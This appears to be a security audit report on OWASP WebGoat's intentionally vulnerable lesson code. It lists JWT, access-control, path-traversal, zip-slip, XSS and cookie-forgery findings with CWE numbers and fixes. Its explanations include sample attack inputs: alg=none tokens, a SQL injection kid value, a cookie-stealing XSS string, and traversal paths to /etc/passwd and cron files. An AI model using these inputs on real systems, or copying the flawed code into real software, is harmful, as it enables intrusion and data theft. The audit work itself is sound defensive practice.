### [HIGH] Hardcoded credentials and JWT signing key in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The user password and the HS512 signing secret are hardcoded in the source. Anyone with access to the code (or the shipped artifact) learns the signing key and can forge arbitrary JWTs accepted by `checkout()` and `newToken()` — e.g. a token with `{"user":"Tom","admin":"true"}` — fully bypassing authentication. Hardcoded passwords also enable direct login as Jerry by anyone who reads the source.

### [HIGH] Unsigned ("alg: none") JWT accepted by token verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
Claims claims = (Claims) jwt.getBody();
String user = (String) claims.get("user");
if ("Tom".equals(user)) {
  if ("none".equals(jwt.getHeader().get("alg"))) {
    return ok(success(this).feedback("jwt-refresh-alg-none").build());
  }
```
- **Explanation**: The parser (jjwt 0.9.x behavior) only verifies a signature when a signature segment is present; a token with header `{"alg":"none"}` and no signature is parsed successfully and its claims are trusted. The code itself confirms this path is reachable (it explicitly rewards `alg=none` with a success result). An attacker crafts `base64({"alg":"none",...}).base64({"user":"Tom",...}).` with an empty signature and is authenticated as Tom at the checkout endpoint — complete authentication bypass via algorithm confusion.

### [HIGH] Refresh token not bound to the user identity (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:120-133`
- **CWE**: CWE-284
- **Evidence**:
```java
Jwt<Header, Claims> jwt =
    Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
user = (String) jwt.getBody().get("user");
refreshToken = (String) json.get("refresh_token");
...
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: The user for whom new tokens are minted is taken from the client-supplied JWT, while the refresh token is validated only against a global, non-user-bound list. An attacker who obtains any single valid refresh token (e.g. by logging in as Jerry with the hardcoded password, or by stealing another user's refresh token) can present it together with a different user's JWT (e.g. Tom's expired token) and receive fresh, valid access tokens for that other user. This allows impersonation of arbitrary users and defeats the purpose of refresh-token binding.

### [MEDIUM] Expired JWTs are accepted as valid authentication
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: When token parsing throws `ExpiredJwtException`, the claims of the expired token are still extracted and used to authorize the request. The expiration claim is effectively ignored: an attacker in possession of a long-expired token (and any valid refresh token) can continue to obtain brand-new access tokens indefinitely. Expired credentials must not be usable to establish a new authenticated session; expiration should terminate the refresh grant and force re-authentication.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded weak JWT signing secret chosen from a tiny dictionary wordlist
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is one of only five hardcoded dictionary words, Base64-encoded. An attacker who obtains any legitimately signed token (e.g., from `/JWT/secret/gettoken`) can brute-force the secret offline against a 5-word wordlist in microseconds, then forge arbitrary tokens — including one with `username=WebGoat` — that will pass signature verification in `login()` (line 63). This defeats the entire authentication integrity of the JWT flow.

### [MEDIUM] Insecure random number generator used to select the JWT secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-338 (Use of Weak Pseudo-Random Number Generator)
- **Evidence**:
```
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is not cryptographically secure; it is seeded with a time-derived value and its output is predictable. Combined with the 5-element pool, the selected secret is trivially predictable by an attacker who knows (or can estimate) the application start time, allowing token forgery without even needing to brute-force. Security-relevant randomness must use `SecureRandom`.

### [LOW] Reflected exception message leaks implementation details
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
    } catch (Exception e) {
      return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
    }
```
- **Explanation**: The raw exception message from the JWT parser is returned verbatim in the HTTP response for arbitrary attacker-supplied tokens. Parsing error details (algorithm mismatch messages, header/claim structure, library internals) help an attacker fingerprint the JWT library version and craft targeted forgery or parser-confusion attacks.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Unsigned ("alg: none") JWT tokens accepted by the parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
Claims claims = (Claims) jwt.getBody();
```
- **Explanation**: The code calls `parse()` instead of `parseClaimsJws()`. In the jjwt API used here, `parse()` accepts compact JWTs that carry no signature segment (two-part `header.payload` tokens, i.e. `alg: none`) and returns the claims without performing any signature verification. An attacker can therefore craft a token `base64(header).base64(payload)` with `{"admin":"true","user":"Tom"}` and no signature, present it as the `access_token` cookie, and pass every check in this endpoint: `vote()` (line 177) accepts them as a valid user, and `resetVotes()` (line 200) sees `admin=true`, allowing full privilege escalation (resetting/manipulating the voting data) without ever knowing the signing key. The same unverified-claims pattern is repeated at lines 177 and 200.

### [HIGH] Hardcoded, guessable JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a hardcoded constant that is merely the Base64 encoding of the dictionary word `"victory"` (`base64("victory") == "dmljdG9yeQ=="`). Anyone with access to the source, the JAR, or a public repository (this is a public OWASP project) can derive the key and forge arbitrary tokens — including `admin=true` tokens for `resetVotes()` and tokens for any user string — completely bypassing authentication and authorization. Secrets must be generated randomly at deployment time and stored outside the codebase.

### [MEDIUM] Authentication decision uses substring matching, allowing user impersonation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-285
- **Evidence**:
```java
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is a single concatenated string and membership is checked with `String.contains()`. Any substring of `"TomJerrySylvester"` is accepted as a valid user: `"Jerry"`, `"Sylvester"`, `"om"`, `"TomJ"`, etc. An attacker can log in as `"Jerry"` (or any fragment) and receive a legitimately signed token whose `user` claim is that fragment; since the same flawed `contains()` check is used in `getVotes()` (line 144) and `vote()` (line 180), the forged identity grants the full `UserView` and voting rights. Even the empty string `""` satisfies `contains()`, yielding a valid token for an empty identity. The check must compare against an exact set of user names (e.g. `Set.of("Tom","Jerry","Sylvester").contains(user)`).

### [LOW] Session token cookie set without HttpOnly or Secure attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie — which carries the bearer credential controlling both authentication and admin authorization — is emitted without `HttpOnly` (readable by any JavaScript, so an XSS anywhere in the application can exfiltrate the token and forge admin requests) and without `Secure` (so it is transmitted in cleartext over plain HTTP). The cookie should be created with `HttpOnly` and `Secure` flags set (and an appropriate `SameSite` policy).

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:70-76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` claim comes directly from the JWT header, which is fully attacker-controlled (the header is base64-decoded by the attacker before signing, so no signature is needed to influence it). The value is concatenated into a SQL query without parameterization or validation. An attacker crafts a token whose header contains e.g. `kid: "x' UNION SELECT 'BASE64_OF_KNOWN_KEY' --"` so the resolver returns a signing key the attacker knows, letting them sign a forged JWT with `username = "Tom"` (the check at lines 92–98 is the only authorization gate for resetting votes). This is an authentication/authorization bypass via SQL injection in the key-resolution path. Beyond forging tokens, the injection also permits arbitrary SQL execution against the application database (e.g., data exfiltration via UNION or stacked queries depending on the driver). Impact is compounded because the raw `SQLException` message is echoed back to the user (line 88: `failed(this).output(errorMessage[0])`), giving an attacker direct feedback (database error-based injection oracle). The fix is to use a `PreparedStatement` with a bound parameter for `kid` and never return raw SQL error messages to clients.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application logs (Log Injection/Bleeding)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The constructor generates the password for the "Admin" account and writes it directly into the application log, merely Base64-encoded (which is trivially reversible, offering no protection). Any attacker or user who can read the application logs — e.g., via a log-viewing feature, log aggregation system, shared hosting, a prior log-poisoning/log-spoofing issue, or an operator with log access — can decode the Base64 string and obtain the valid Admin password. They can then call `POST /LogSpoofing/log-bleeding` with `username=Admin` and the recovered password to pass the check (line 43), impersonating the privileged Admin identity. Credentials (even temporary ones) should never be logged in any reversible form; this is a classic "log bleeding" weakness where logs become an unintended credential store.

### [LOW] Plaintext password comparison and in-memory secret without hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:43`
- **CWE**: CWE-256 (Plaintext Storage of a Password)
- **Evidence**:
```java
if (username.equals("Admin") && password.equals(this.password)) {
```
- **Explanation**: The secret is held in plaintext in a `String` field and verified with a direct equality comparison rather than a salted hash (e.g., BCrypt) and constant-time comparison. A heap dump, memory inspection, or debugger access exposes the working secret, and the non-constant-time comparison is in principle subject to timing side channels. Impact is limited here because the secret is a per-instance random UUID, but it remains a concrete credential-handling weakness: secrets should be stored/verified as hashes using constant-time comparison.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via unsanitized user input echoed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The user-supplied `username` parameter is actively converted into HTML (`\n` → `<br/>`) and then reflected back verbatim in the `AttackResult.output` field, which the client renders as HTML in the lesson page. The only "sanitization" is a blocklist check for the literal strings `<p>` and `<div>`; any other HTML/JavaScript payload passes through untouched. An attacker can submit a username such as `<br/>admin<img src=x onerror=alert(document.cookie)>` (or `<br/>admin<script>...</script>`), which satisfies the success condition (`indexOf("<br/>") < indexOf("admin")`) and is returned in the response. When the victim's browser renders the result, the injected script executes in the context of the application origin, enabling session/cookie theft or actions on behalf of the logged-in user. Even in the failure branches the crafted input is reflected, so the injection works regardless of the lesson's pass/fail logic. The output should be HTML-encoded (or returned as plain text without the newline→`<br/>` transformation) before being placed into the response.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password-derived hash uses fast unsalted SHA-256 with a static, predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (CWE-759/CWE-760 also apply: no per-user salt / predictable static salt)
- **Evidence**:
```java
protected String genUserHash(String username, String password, String passwordSalt)
    throws Exception {
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
}
```
- **Explanation**: The hash is computed over `password + staticSalt + username` with a single fast SHA-256 digest instead of a memory-hard KDF (bcrypt/scrypt/PBKDF2/Argon2). The salt is a global, static value shared by all users and known to anyone who can read the code or obtain one hash, so it provides no rainbow-table or cross-user protection. Because the resulting `userHash` is stored in a display object intended to be rendered for admins, any disclosure of it (e.g., serialized to a view/JSON response, logs, or a broken-access-control leak of the admin endpoint) gives attackers a password verifier they can brute-force offline at billions of guesses per second with the salt and username already known. A compromised hash therefore effectively compromises the user's password, enabling credential stuffing and account takeover.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded, predictable password salts
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: These constants define fixed, compile-time salts used for password hashing in the associated lesson functionality. Salting passwords with a static, source-code-visible value defeats the purpose of salting: every user with the same password produces the same hash, enabling rainbow-table/precomputation attacks, and any attacker with access to the source (or the compiled artifact) knows the salt. In this specific case the constants are intentionally insecure — they are part of a WebGoat training exercise (the names literally say "DeliberatelyInsecure") — so within this repository they are by design; however, if this pattern were copied into production code, it would constitute a real password-hashing weakness. Proper remediation in real code is to use a per-user random salt generated by the password hashing library (e.g., bcrypt, scrypt, Argon2, or PBKDF2 with `SecureRandom` salts).

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user creation endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-88`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
```
- **Explanation**: The `addUser` endpoint accepts a `User` object directly from the request body and persists it without any authorization check — unlike `usersFixed()`, which verifies `currentUser.isAdmin()`. Any authenticated (or, depending on the app's security config, even unauthenticated) user can POST to `/access-control/users` and create arbitrary accounts, including accounts with admin privileges if the `User` object's role/admin field is bindable from JSON (mass assignment). The commented-out DELETE endpoint confirms authorization was intended but never implemented. An attacker can escalate privileges by creating an admin account.

### [HIGH] Unauthorized disclosure of all user records including password material
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-200
- **Evidence**:
```java
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
and
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: Both GET handlers on `/access-control/users` return the full user list to any caller with no ownership or role check (contrast with `usersFixed()`, which does check `isAdmin()`). `DisplayUser` is constructed with the password salt, meaning password hash/salt material for every account is exposed to non-privileged users, enabling offline password cracking and account enumeration. This is a broken access control / sensitive data exposure issue.

### [LOW] Hardcoded, predictable password salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43,57,70`
- **CWE**: CWE-760
- **Evidence**:
```java
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: Password hashing uses fixed, compile-time constants (`PASSWORD_SALT_SIMPLE`, `PASSWORD_SALT_ADMIN`) imported from `MissingFunctionAC` rather than per-user random salts. Since the salt is static and shipped in the source, an attacker who obtains the password hashes (see the disclosure issue above) can attack all users simultaneously with precomputed/rainbow-table style attacks and can distinguish admin vs. regular accounts by which salt was applied. Per-user random salts should be used instead.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation of scheme, host, or allowlist. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` (or `url=//evil.example.com`, or `url=https://trusted.com@evil.example.com`) and distribute it to victims. Because the redirect originates from the trusted application domain, victims are more likely to trust the link, enabling phishing, credential harvesting, or malware delivery. The redirect also leaks any sensitive fragments/headers the user carries when following it. Even though the code comment states it is intentionally vulnerable for a lesson, it is an exploitable open redirect present in the deployed application and is reported as such.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path traversal via unsanitized `fullName` parameter in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-44`
- **CWE**: CWE-22
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter is attacker-controlled and is passed, without any validation, canonicalization, or filename sanitization, to `ProfileUploadBase.execute()`, which uses it to construct the destination path for the uploaded file inside the user's profile directory (e.g., `new File(uploadDirectory, fullName)`). An attacker can supply a value such as `../../../../../etc/passwd` or `../../../webgoat/lessons/...` to write the uploaded file to arbitrary locations on the server filesystem outside the intended upload directory (CWE-22), or omit `fullName` so that the raw multipart filename (also attacker-controlled) is used, achieving the same traversal. Impact includes arbitrary file overwrite/write, which can lead to remote code execution (e.g., overwriting configuration or executable resources) or corruption of server files. The companion `GET /PathTraversal/profile-picture` endpoint serves the stored file by username, so traversal values stored during upload can also be leveraged to read files back through that endpoint. The parameter should be sanitized (strip path separators, resolve and verify the canonical path stays within the upload directory).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in uploaded file name allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is fully attacker-controlled and is passed directly as the child name of `File`. No canonicalization or validation is performed before writing. A request with `fullName=../../../../etc/webgoat-pwned.jsp` (or on Windows `..\..\..\temp\evil.jsp`) causes `FileCopyUtils.copy()` to create/overwrite a file outside the intended upload directory with attacker-supplied content. This enables arbitrary file creation/overwrite with the privileges of the application (e.g., overwriting configuration files, dropping webshell-like content into served directories). The `attemptWasMade()` check only happens *after* the write, so the file is already written when the traversal is detected.

### [HIGH] Path traversal and arbitrary recursive directory deletion via username
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is concatenated into the directory path without sanitization. A username such as `../../..` resolves the target outside `webGoatHomeDirectory`, and if that directory exists it is **recursively deleted** (`FileSystemUtils.deleteRecursively`) before being recreated. An attacker can therefore wipe arbitrary directories writable by the application (e.g., the entire WebGoat home, uploaded lesson data, or other users' data), causing denial of service and data destruction. The same unsanitized concatenation also lets the attacker cause directory creation at arbitrary locations.

### [HIGH] Arbitrary file read via username traversal in profile picture retrieval
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103-113`
- **CWE**: CWE-22
- **Evidence**:
```java
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
...
try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
  return Base64.getEncoder().encode(FileCopyUtils.copyToByteArray(inputStream));
}
```
- **Explanation**: The `username` used to build the read path is not validated, so a crafted username containing `../` sequences makes `listFiles()` enumerate an arbitrary directory outside the intended upload folder. Additionally, even though files are filtered by extension (`jpg`/`png`), the stream actually reads `profileDirectoryFiles[0]` — the *first file in the directory regardless of the filter* — and returns its contents Base64-encoded in the HTTP response. An attacker can therefore read arbitrary files on the server (e.g., `/etc/passwd`, application configuration files containing secrets) as long as the target directory contains at least one file, exfiltrating them via the profile picture endpoint.

### [LOW] Directory listing information disclosure in error feedback
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
return informationMessage(this)
    .feedback("path-traversal-profile-updated")
    .feedbackArgs(uploadedFile.getAbsoluteFile())
    .build();
```
- **Explanation**: The absolute server filesystem path of the written file is reflected back to the client in the response. Combined with the traversal above, this gives an attacker reliable feedback about where files land on the server filesystem, easing exploitation of the path traversal write primitive.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization via single-pass "../" removal
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a single, non-iterative `String.replace("../", "")` on the user-controlled `fullName` parameter. This blacklist-style sanitization is trivially bypassable: a payload such as `....//....//....//etc/hostname` (or `..././..././`) collapses back into `../` after the one-pass removal, e.g. `....//` → `../`. An attacker can therefore still submit a crafted filename containing traversal sequences, which is then handed to the upload logic in `ProfileUploadBase.execute()`, allowing arbitrary file write outside the intended profile directory (e.g., overwriting files or planting content in the server's web-accessible or configuration directories). Since `fullName` is fully attacker-controlled via the multipart request, this constitutes an exploitable path traversal / unrestricted file upload weakness. A robust fix requires canonicalizing the input (`Files.normalize`) and rejecting (not rewriting) any resolved path that escapes the intended base directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal / arbitrary file read bypassing blacklist via URL-encoded input
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter operates on the *raw* query string (`getQueryString()`), while the file path is built from the *decoded* parameter (`getParameter("id")`). An attacker supplies the traversal payload URL-encoded, e.g. `GET /PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret.jpg` or `?id=%2e%2e%2f%2e%2e%2fetc%2fpasswd.jpg`. The raw string contains neither `..` nor `/`, so the check passes; after decoding, `new File(catPicturesDirectory, "../path-traversal-secret.jpg")` resolves outside the intended directory and the file contents are returned to the client (`FileCopyUtils.copyToByteArray`). On Windows, `..\` also bypasses the check since backslash is not filtered. Impact: arbitrary read of any file whose name ends in `.jpg` (including the stored secret), and the incomplete blacklist (CWE-184) is trivially circumvented. The correct fix is canonicalization plus validation of the resolved path against the base directory (e.g. `Path.normalize().startsWith(basePath)`), not a blacklist.

### [MEDIUM] Arbitrary directory listing disclosure via path traversal in error path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the endpoint returns a comma-delimited listing of `catPicture.getParentFile()` — the parent directory of the attacker-controlled traversal path. Using the same encoding bypass as above (e.g. `?id=%2e%2e%2f%2e%2e%2fnonexistent`), an attacker can enumerate the contents of arbitrary directories on the server host (e.g. the user home directory, application configuration directories), disclosing file names that aid further attacks such as locating configuration or credential files.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip: unvalidated zip entry paths allow arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-23
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name (`e.getName()`) is attacker-controlled and is used directly to build the destination path without any canonicalization or containment check. A malicious archive containing an entry named `../../../../etc/cron.d/pwn` (or `..\\..\\webapps\\shell.jsp` on Windows) causes `Files.copy` to write outside the temporary directory, overwriting arbitrary files writable by the application user (e.g., `~/.ssh/authorized_keys`, cron jobs, application config). `StandardCopyOption.REPLACE_EXISTING` allows silent overwriting of existing files. The correct fix is to verify the canonical path of `f` starts with `tmpZipDirectory` (or use `ZipSecureFile` / a safe extraction library) before copying.

### [HIGH] Path traversal via user-supplied upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-23
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled (it comes from the multipart request headers and may contain path components such as `../../../etc/passwd` or an absolute path like `/tmp/evil.zip`, which `Path.resolve` honors). The resolved path is used as the write destination without sanitization, so an attacker can write the uploaded zip contents to an arbitrary location reachable by the server process, not just the temp directory. The filename should be reduced to its base name (`Paths.get(filename).getFileName()`) or replaced with a server-generated random name.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable session cookie (encoding used instead of cryptographic protection)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-98`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-287 (Improper Authentication)
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
        cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
        // for providing some instructive guidance, we won't return 4xx error here
        return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
            return success(this).build();
        }
```
- **Explanation**: The `spoof_auth` cookie is treated as an authentication credential, but it contains only an *encoded* (not encrypted or integrity-protected) username produced by `EncDec.encode()` (a reversible encoder, effectively Base64). There is no signature, MAC, or server-side session state to verify the cookie was issued by the server. An attacker who observes or guesses the encoding can forge a cookie for any known username — e.g. `EncDec.encode("tom")` — and the `cookieLoginFlow` will authenticate them as that user, granting the privileges of `tom` (and trivially any other account in the map) without knowing the password. This is the classic broken-authentication pattern of storing identity in a client-controlled, unsigned token.

### [LOW] Hardcoded plaintext credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid username/password pairs, including an `admin` account, are hardcoded in the source. Anyone with access to the source or the compiled artifact can extract these credentials and log in as `admin` via `credentialsLoginFlow`, bypassing any external authentication. Credentials should be stored externally (e.g., hashed in a credential store), never in code.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

